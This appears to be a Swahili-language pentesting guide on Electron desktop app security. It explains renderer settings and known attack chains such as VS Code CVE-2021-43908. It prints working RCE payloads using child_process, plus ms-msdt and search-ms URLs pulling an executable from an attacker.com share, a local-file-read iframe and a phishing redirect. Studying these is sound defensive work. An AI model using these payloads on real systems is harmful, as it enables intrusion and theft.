# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Programu za Kompyuta za Mezani za Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Utangulizi

Electron huunganisha mchakato mkuu wa **Node.js** wenye haki za juu na michakato ya uonyeshaji ya **Chromium**. Electron si kivinjari cha wavuti: msimbo wa programu unaweza kuweka wazi kimakusudi uwezo kama vile kufikia mfumo wa faili na shell, kwa hivyo kupakia maudhui yasiyoaminika kunahitaji mipaka iliyobuniwa kwa umakini zaidi kuliko tovuti ya kawaida.<sup>[[21]](#references)</sup>

Msimbo wa programu ya Electron mara nyingi hufungashwa katika kumbukumbu ya `.asar`. Itoe kwenye kumbukumbu hiyo kabla ya kukagua msimbo chanzo:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Faili ya `package.json` ya programu inaonyesha sehemu yake kuu ya kuanzia. Faili hiyo kwa kawaida huunda madirisha ya renderer na kuweka mipangilio yake ya `webPreferences` inayoathiri usalama.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron ina aina mbili kuu za michakato:

- Mchakato Mkuu (una ufikiaji kamili wa NodeJS)
- Mchakato wa Uonyeshaji (unapaswa kuwa na ufikiaji wenye vikwazo wa NodeJS kwa sababu za usalama)

![Programu za Kompyuta za Electron - Utangulizi: Mchakato wa Uonyeshaji (unapaswa kuwa na ufikiaji wenye vikwazo wa NodeJS kwa sababu za usalama)](<../../images/image (182).png>)

**Mchakato wa uonyeshaji** utakuwa dirisha la kivinjari linalopakia faili:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**Mchakato mkuu** husanidi kila mchakato wa renderer, kwa kawaida wakati wa kuunda `BrowserWindow`. Mipangilio salama hupunguza uwezekano wa udhibiti wa renderer na mshambuliaji kusababisha utekelezaji wa msimbo asilia, lakini haifanyi maudhui yasiyoaminika kuwa salama yenyewe.<sup>[[21]](#references)[[22]](#references)</sup>

Kagua angalau mipangilio hii ya renderer:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** ni `false` kwa chaguo-msingi. Kuiwezesha huipa JavaScript ya renderer ufikiaji wa API za Node.js na pia huzima sandbox ya renderer hiyo.
- **`contextIsolation`** ni `true` kwa chaguo-msingi. Hutenganisha muktadha wa JavaScript wa ukurasa na muktadha unaotumiwa na hati za preload na mifumo ya ndani ya Electron.
- **`preload`** haina njia ya faili ya chaguo-msingi. Hati ya preload iliyosanidiwa huendeshwa kabla ya hati za ukurasa na inaweza kufichua API zenye wigo finyu kupitia `contextBridge`.
- **`sandbox`** ni `true` kwa chaguo-msingi tangu Electron 20. Huzuia ufikiaji wa renderer kwa rasilimali za mfumo wa uendeshaji; kuweka `nodeIntegration: true` huizima.
- **`nodeIntegrationInWorker`** ni `false` kwa chaguo-msingi na hudhibiti ujumuishaji wa Node.js katika Web Workers.
- **`nodeIntegrationInSubFrames`** ni `false` kwa chaguo-msingi.
  - Ikiwa **`nodeIntegration`** **imewezeshwa**, hii ingeruhusu matumizi ya **API za Node.js** katika kurasa za wavuti **zinazopakiwa ndani ya iframe** katika programu ya Electron.
  - Ikiwa **`nodeIntegration`** **imezimwa**, basi hati za preload zitapakiwa ndani ya iframe

Mfano wa usanidi:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Baadhi ya **payload za RCE** kutoka [hapa](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Kushughulikia madirisha ibukizi katika mionekano ya awali iliyopachikwa

Programu ya Electron inapopachika HTML inayoweza kuendesha script na kurekebisha `window.open` katika mwonekano wa awali pekee, fremu mpya ya ndani inayoundwa bado inaweza kutoa ufikiaji wa API ya madirisha ibukizi ambayo haijarekebishwa. Katika programu ya ChatGPT Classic iliyoripotiwa, mwito huo ulifungua dirisha ibukizi bila kitendo cha mtumiaji. Hili lilikuwa mahsusi kwa programu hiyo, na mwonekano wa awali ulirekebishwa baadaye. Tazama [mbinu ya madirisha ibukizi ya fremu ya ndani](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) kwa masharti ya awali ya sandbox na mfano.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Kunasa trafiki

Rekebisha usanidi wa start-main na uongeze matumizi ya proxy kama vile:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Ufuatiliaji tuli wa mpaka kutoka ASAR hadi msimbo asilia kwa kutumia REA

**REA** inaweza kusoma ASAR au saraka ya programu iliyotolewa bila kutekeleza JavaScript bootstrap yake. Grafu yake ya programu hurekodi sehemu za kuingilia za package, moduli zilizofungamanishwa, mipangilio ya `BrowserWindow` na preload, wanachama wa `contextBridge`, usajili wa IPC, maombi ya native add-on na utambulisho wa source map. Hii hutoa mahali pa kuanzia kwa kufuatilia uwezo unaopatikana kwa renderer kuelekea handler yenye mamlaka maalumu katika main process.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Kwa mfuatano halisi wa herufi wa kipengele, pitisha rekodi nzima ya Evidence kama `application` na ubadilishe mbegu kwa ile iliyoonekana kwenye lengo:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Mtiririko uleule wa kazi wa `trace_application_feature` pia unakubali API member, IPC channel au module iliyoonekana kama sehemu ya kuanzia. Linganisha njia ya handler, vipengele vinavyoweza kufanya uthibitishaji na ukabidhishaji kwa msimbo wa native vinavyopatikana na maeneo ya msimbo chanzo yaliyorudishwa. `invoke` ya renderer hulingana tu na mgombea mmoja wa kipekee wa `ipcMain.handle`/`handleOnce` kwenye channel ileile iliyoandikwa moja kwa moja; `send` pia inahitaji mgombea mmoja wa kipekee wa `ipcMain.on`/`once`/`addListener`. Handler zinazobainishwa kwa njia ya dynamic au zilizojirudia hubaki bila kutatuliwa. Member ya `.node` iliyoombwa si export ya native iliyothibitishwa; Evidence inayolingana ya Hopper/Ghidra lazima iwe na digest ileile ya artifact kabla ya kufikia hitimisho hilo. Pia, uwezekano wa kufikia njia kulingana na uchanganuzi wa static hauthibitishi kwamba njia hiyo ilitekelezwa.<sup>[[24]](#references)[[25]](#references)</sup>

Kwa mpaka wa uaminifu kati ya renderer na main na uthibitishaji wa handler, angalia [RCE ya Electron contextIsolation kupitia IPC](electron-contextisolation-rce-via-ipc.md).

Kwa uchunguzi zaidi wa msimbo wa native kupitia provider, angalia [Zana za Reverse Engineering na Mbinu za Msingi](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Sehemu zinazoweza kushambuliwa za usasishaji wa kiotomatiki wa Electron

Kwa uadilifu wa release-feed, rollback, mkanganyiko wa signed-channel na TOCTOU ya staging-file, angalia [Mipaka ya uaminifu ya usasishaji wa kiotomatiki wa Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Uingizaji wa Msimbo wa Ndani wa Electron

Ukiwa na uwezo wa kuandika ndani ya app iliyosakinishwa au kutumia zana za instrumentation, angalia [Uingizaji wa msimbo wa ndani wa Electron na kubadilisha V8 snapshot](electron-local-code-injection-and-snapshot-tampering.md) kwa njia za ASAR/main-process na V8 snapshot, pamoja na viungo mahususi vya kila mfumo wa uendeshaji.

## RCE: XSS + nodeIntegration

Ikiwa **nodeIntegration** imewekwa kuwa **on**, JavaScript ya ukurasa wa wavuti inaweza kutumia vipengele vya Node.js kwa urahisi kwa kuita tu `require()`. Kwa mfano, hivi ndivyo programu ya calc inavyoweza kutekelezwa kwenye Windows:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Skripti iliyobainishwa katika mpangilio huu h**upakiwa kabla ya skripti nyingine kwenye renderer**, hivyo ina **ufikiaji usio na kikomo wa API za Node**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Kwa hiyo, script inaweza kusafirisha node-features kwenye kurasa:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Ikiwa `contextIsolation` imewashwa, hii haitafanya kazi**

## RCE: XSS + contextIsolation

_**contextIsolation**_ huanzisha **miktadha iliyotenganishwa kati ya skripti za ukurasa wa wavuti na msimbo wa ndani wa JavaScript wa Electron** ili utekelezaji wa JavaScript wa kila upande usiathiri upande mwingine. Hiki ni kipengele muhimu ili kuondoa uwezekano wa RCE.

Ikiwa miktadha haijatenganishwa, mshambuliaji anaweza:

1. Kutekeleza **JavaScript yoyote katika renderer** (XSS au kuelekeza kwenye tovuti za nje)
2. **Kubadilisha method iliyojengewa ndani** inayotumiwa katika preload au msimbo wa ndani wa Electron kwa function yake mwenyewe
3. **Kusababisha** matumizi ya **function iliyobadilishwa**
4. RCE?

Kuna sehemu 2 ambapo method zilizojengewa ndani zinaweza kubadilishwa: katika msimbo wa preload au katika msimbo wa ndani wa Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Kukwepa tukio la kubofya

Ikiwa kuna vizuizi vinavyotumika unapobofya kiungo, huenda ukaweza kuvivuka **kwa kubofya kwa kitufe cha kati cha kipanya** badala ya kubofya kwa kawaida kwa kitufe cha kushoto.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE kupitia shell.openExternal

Kwa maelezo zaidi kuhusu mifano hii, angalia [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) na [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Unapotekeleza programu ya kompyuta ya mezani ya Electron, ni muhimu kuhakikisha mipangilio sahihi ya `nodeIntegration` na `contextIsolation`. Imethibitishwa kuwa **utekelezaji wa msimbo wa mbali upande wa mteja (RCE)** unaolenga preload scripts au msimbo asilia wa Electron kutoka kwenye main process unazuiwa ipasavyo mipangilio hii inapowekwa.

Mtumiaji anapoingiliana na viungo au kufungua madirisha mapya, event listeners maalumu huanzishwa, na ni muhimu kwa usalama na utendaji wa programu:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Listener hizi **hubadilishwa na programu ya kompyuta ya mezani** ili kutekeleza **mantiki yake ya biashara**. Programu hutathmini ikiwa kiungo kinachofunguliwa kinapaswa kufunguliwa ndani ya programu au katika kivinjari cha wavuti cha nje. Uamuzi huu kwa kawaida hufanywa kupitia function, `openInternally`. Ikiwa function hii inarudisha `false`, inaonyesha kwamba kiungo kinapaswa kufunguliwa nje ya programu kwa kutumia function ya `shell.openExternal`.

**Hapa kuna pseudocode iliyorahisishwa:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Mbinu bora za usalama za Electron JS zinashauri kutokubali maudhui yasiyoaminika kupitia function ya `openExternal`, kwa kuwa hilo linaweza kusababisha RCE kupitia itifaki mbalimbali. Mifumo ya uendeshaji inaunga mkono itifaki tofauti zinazoweza kuanzisha RCE. Kwa mifano ya kina na maelezo zaidi kuhusu mada hii, unaweza kurejelea [rasilimali hii](https://positive.security/blog/url-open-rce#windows-10-19042), ambayo inajumuisha mifano ya itifaki za Windows zinazoweza kutumia udhaifu huu.<sup>[[10]](#references)</sup>

Katika macos, function ya `openExternal` inaweza kutumiwa vibaya kutekeleza amri zozote, kama ilivyo katika `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Mifano ya matumizi mabaya ya itifaki za Windows ni pamoja na:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + preload IPC yenye udhaifu + shell.openExternal

Udhaifu huu unaweza kupatikana katika **[ripoti hii](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** ni **kipengele kilichoachwa kutumika** kinachoruhusu matumizi ya **NodeJS** katika **renderer process**, na kinapaswa kuzimwa kwa sababu kinaruhusu kupakia script ndani ya muktadha wa preload kama hivi:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Kwa hiyo, mshambuliaji anayefanikiwa kupakia ukurasa wowote anaweza kutumia tag hiyo **kupakia preload script yoyote**.

Kisha preload script hii ilitumiwa vibaya kuita **huduma ya IPC yenye udhaifu (`skype-new-window`)** iliyokuwa ikiita **`shell.openExternal`** ili kupata RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Kusoma Faili za Ndani: XSS + contextIsolation

**Kuzima `contextIsolation` huwezesha matumizi ya tagi za `<webview>`**, zinazofanana na `<iframe>`, kusoma na kutoa faili za ndani. Mfano uliotolewa unaonyesha jinsi ya kutumia udhaifu huu kusoma yaliyomo kwenye faili za ndani:<sup>[[2]](#references)</sup>

![RCE: webviewTag + preload IPC yenye udhaifu + shell.openExternal - Kusoma Faili za Ndani: XSS + contextIsolation: Kuzima contextIsolation huwezesha matumizi ya tagi, zinazofanana na , ili...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Zaidi ya hayo, mbinu nyingine ya **kusoma faili ya ndani** inaelezwa, ikionyesha udhaifu mkubwa wa kusoma faili za ndani katika programu ya kompyuta ya mezani ya Electron. Mbinu hii inahusisha kuingiza script ili kutumia udhaifu wa programu na kutoa data:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Chromium ya Zamani**

Ikiwa toleo la **Chromium** lililojumuishwa kwenye programu ni la zamani na lina udhaifu unaojulikana, huenda ikawezekana kuutumia udhaifu huo na kubadilisha XSS kuwa RCE.<sup>[[20]](#references)</sup>\
Unaweza kuona mfano katika **maelezo haya ya kiufundi**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Wizi wa Taarifa kwa Phishing kupitia Kukwepa regex ya URL ya Ndani**

Ukipata XSS lakini **huwezi kusababisha RCE au kuiba faili za ndani**, bado unaweza kujaribu **kuiba taarifa za kuingia kwa kutumia phishing**.<sup>[[1]](#references)</sup>

Kwanza, kagua msimbo wa frontend ili kubaini kinachotokea URL mpya inapofunguliwa:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Mwito wa **`openInternally`** huamua ikiwa kiungo cha jukwaa kitafunguka katika **dirisha la programu ya kompyuta** au ikiwa rasilimali ya mhusika mwingine itafunguka katika kivinjari cha mfumo.

Ikiwa regex ya orodha ya URL zinazoruhusiwa ya kitendakazi hicho inaweza kukwepwa—kwa mfano, kwa sababu nukta katika jina la seva hazikuwekewa alama ya kutoroka—mshambuliaji anaweza kutumia vibaya XSS kufungua kidokezo kinachoaminika cha kuomba taarifa za kuingia kwenye miundombinu inayodhibitiwa na mshambuliaji:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Itifaki ya `file://`

Kama ilivyotajwa katika [mwongozo wa usalama wa Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), kurasa zinazoendeshwa kupitia **`file://`** hupata ufikiaji mpana wa faili. Kwa hiyo, **XSS inaweza kutumika kupakia faili zozote** kutoka kwenye mashine ya mtumiaji. **Itifaki maalum** iliyoundwa ipasavyo inaweza kuzuia ufikiaji kwa seti mahususi ya faili.<sup>[[21]](#references)</sup>

Kwa njia tofauti ya kukwepa mipaka ya ufikiaji wa faili katika muktadha wa worker kwenye maonyesho ya awali ya desktop assistant, angalia [mipaka ya uaminifu ya kivinjari kilichopachikwa katika msaidizi wa AI](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Moduli ya Remote

Moduli ya Electron Remote huruhusu **michakato ya renderer kufikia API za mchakato mkuu**, na hivyo kuwezesha mawasiliano ndani ya programu ya Electron. Hata hivyo, kuwezesha moduli hii huleta hatari kubwa za usalama. Hupanua eneo la programu linaloweza kushambuliwa, na kuifanya iwe rahisi zaidi kuathiriwa na udhaifu kama vile mashambulizi ya cross-site scripting (XSS).

> [!TIP]
> Ingawa moduli ya **remote** huonyesha baadhi ya API kutoka mchakato mkuu kwa michakato ya renderer, si rahisi kupata RCE kwa kutumia vibaya vipengele hivyo pekee. Hata hivyo, vipengele hivyo vinaweza kufichua taarifa nyeti.

> [!WARNING]
> Programu nyingi ambazo bado zinatumia moduli ya remote hufanya hivyo kwa namna ambayo **inahitaji NodeIntegration iwezeshwe** katika mchakato wa renderer, jambo ambalo ni **hatari kubwa sana ya usalama**.

Moduli ya `remote` iliyojengewa ndani ya Electron ilitangazwa kuwa imepitwa na wakati na baadaye ikaondolewa; programu ambazo bado zinahitaji utaratibu wake zinaweza kutumia kifurushi tofauti cha `@electron/remote`. Kwa sababu ya athari zake kwa usalama na utendaji, epuka kuwapa renderer zisizoaminika uwezo wa aina ya remote.

Kwa `@electron/remote`, lazima kwanza **ianzishwe katika mchakato mkuu**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Kisha mchakato wa renderer unaweza kuingiza objects kutoka kwenye module:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

**[Chapisho la blogu](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** linaonyesha baadhi ya **function** za kuvutia zinazotolewa na object **`app`** kutoka kwenye moduli ya remote:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Huanzisha upya** programu kwa **kufunga** instance ya sasa na **kuzindua** mpya. Ni muhimu kwa **masasisho ya programu** au **mabadiliko makubwa ya hali**.
- **`app.setAppLogsPath([path])`**  
   - **Hubainisha** au **huunda** saraka ya kuhifadhi **logi za programu**. Logi zinaweza **kuchukuliwa** au **kubadilishwa** kwa kutumia **`app.getPath()`** au **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Husajili** executable ya sasa kuwa **kishughulikiaji chaguomsingi** cha **protocol** iliyobainishwa. Unaweza kutoa **path maalumu** na **arguments** ikihitajika.
- **`app.setUserTasks(tasks)`**  
   - **Huongeza** tasks kwenye **kategoria ya Tasks** katika **Jump List** (kwenye Windows). Kila task inaweza kudhibiti jinsi programu **inavyozinduliwa** au **arguments** zinazopitishwa.
- **`app.importCertificate(options, callback)`**  
   - **Huleta** **cheti cha PKCS#12** kwenye **hifadhi ya vyeti** ya mfumo (Linux pekee). **Callback** inaweza kutumika kushughulikia matokeo.
- **`app.moveToApplicationsFolder([options])`**  
   - **Huhamisha** programu hadi kwenye **folda ya Applications** (kwenye macOS). Husaidia kuhakikisha **usakinishaji wa kawaida** kwa watumiaji wa Mac.
- **`app.setJumpList(categories)`**  
   - **Huweka** au **huondoa** **Jump List maalumu** kwenye **Windows**. Unaweza kubainisha **kategoria** ili kupanga jinsi tasks zinavyoonekana kwa mtumiaji.
- **`app.setLoginItemSettings(settings)`**  
   - **Husanidi** ni **executables** zipi zinazozinduliwa wakati wa **kuingia kwenye mfumo**, pamoja na **chaguo** zake (macOS na Windows pekee).
  
Mfano:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>Moduli ya systemPreferences

**API kuu** ya kufikia mapendeleo ya mfumo na **kutoa matukio ya mfumo** katika Electron. Mbinu kama **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault**, na **setUserDefault** zote ni **sehemu ya** moduli hii.

**Mfano wa matumizi:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Husikiliza** **arifa asilia za macOS** kwa kutumia NSDistributedNotificationCenter.  
* Kabla ya **macOS Catalina**, ungeweza kunasa **arifa zote** zinazosambazwa kwa kupitisha **nil** kwa CFNotificationCenterAddObserver.  
* Baada ya **Catalina / Big Sur**, programu zilizo kwenye sandbox bado zinaweza **kujisajili** kwa **matukio mengi** (kwa mfano, **kufungwa na kufunguliwa kwa skrini**, **kuunganishwa kwa hifadhi**, **shughuli za mtandao**, n.k.) kwa kusajili arifa **kwa jina**.

### **getUserDefault / setUserDefault**

* **Huunganishwa** na **NSUserDefaults**, ambayo huhifadhi mapendeleo ya **programu** au ya **jumla** kwenye macOS.
    
* **getUserDefault** inaweza **kurejesha** taarifa nyeti, kama vile **maeneo ya faili zilizotumiwa hivi karibuni** au **eneo la kijiografia la mtumiaji**.
    
* **setUserDefault** inaweza **kubadilisha** mapendeleo haya, na huenda ikaathiri **mipangilio** ya programu.
    
* Katika **matoleo ya zamani ya Electron** (kabla ya v8.3.0), ni **standard suite** pekee ya NSUserDefaults iliyokuwa **inafikika**.

## Shell.showItemInFolder

Chaguo hili la kukokotoa huonyesha faili iliyotolewa katika kidhibiti faili. Kwenye mifumo na matoleo yaliyoathiriwa, kitendo hicho **kingeweza kutekeleza faili kiotomatiki**.

Kwa maelezo zaidi, angalia [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Sera ya Usalama wa Maudhui

Programu za Electron zinapaswa kuwa na **Sera ya Usalama wa Maudhui (CSP)** ili **kuzuia mashambulizi ya XSS**. **CSP** ni **kiwango cha usalama** kinachosaidia **kuzuia** **utekelezaji** wa **code isiyoaminika** kwenye kivinjari.

Kwa kawaida **huwekwa** katika faili ya **`main.js`** au katika kiolezo cha **`index.html`**, huku CSP ikiwa ndani ya **meta tag**.

Kwa maelezo zaidi, angalia:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP ya Webview + uaminifu wa postMessage + upakiaji wa faili ya ndani (VS Code 1.63)

Msururu huu wa mashambulizi halisi uliathiri Visual Studio Code 1.63 (CVE-2021-43908) na unaonyesha jinsi XSS moja inayoendeshwa na markdown katika webview inavyoweza kupandishwa hadi RCE kamili wakati CSP, postMessage, na scheme handlers zimesanidiwa vibaya. PoC inayopatikana hadharani: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Muhtasari wa msururu wa mashambulizi
- XSS ya kwanza kupitia CSP ya webview: CSP iliyozalishwa ilijumuisha `style-src 'self' 'unsafe-inline'`, ikiruhusu kuingiza code kupitia inline/style katika mazingira ya `vscode-webview://`. Payload ilituma ombi kwa `/stealID` ili kutoa extensionId ya webview iliyolengwa.
- Kuunda URL ya webview iliyolengwa: Kutumia ID iliyovuja kuunda `vscode-webview://<extensionId>/.../<publicUrl>`.
- XSS ya pili kupitia uaminifu wa postMessage: Webview ya nje iliamini `window.postMessage` bila ukaguzi mkali wa asili au aina ya ujumbe na ilipakia HTML ya mshambuliaji ikiwa na `allowScripts: true`.
- Upakiaji wa faili ya ndani kupitia kuandika upya scheme/njia: Payload iliandika upya `file:///...` kuwa `vscode-file://vscode-app/...` na kubadilisha `exploit.md` na `RCE.html`, ikitumia vibaya uthibitishaji dhaifu wa njia ili kupakia rasilimali ya ndani yenye haki maalumu.
- RCE katika mazingira yenye Node: HTML iliyopakiwa ilitekelezwa huku Node APIs zikipatikana, na hivyo kuwezesha utekelezaji wa amri za mfumo wa uendeshaji.

Mfano wa mbinu ya msingi ya RCE katika mazingira ya mwisho
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Masomo yanayohusiana kuhusu masuala ya uaminifu ya postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: mikato ya webview iliyobuniwa kwa njia bandia + madaraja ya amri za extension yanayofafanuliwa kwa matamko

Kwa usakinishaji wa extension ya VS Code na utekelezaji wa `activate()` badala ya kuvuka mpaka wa uaminifu wa webview, angalia [utekelezaji kupitia usambazaji wa extension ya VS Code](../vscode-extension-abuse.md).

Aina tofauti ya kuvuka mpaka wa webview ya VS Code ilijitokeza Juni 2026: **JavaScript isiyoaminika ndani ya webview ya notebook/preview ingeweza kubuni mikato ya jumla yenye mamlaka** kwa sababu preload ya webview ilipeleka data ya `keydown` kwa workbench ya host, nayo host iliichukulia kama ingizo halisi la mtumiaji.<sup>[[14]](#references)</sup>

Hili ni sehemu ya historia pana ya mashambulizi dhidi ya mipaka ya uaminifu ya IDE, ambapo maudhui yanayodhibitiwa na mradi hufikia vipengele vya editor vyenye mamlaka.<sup>[[19]](#references)</sup>

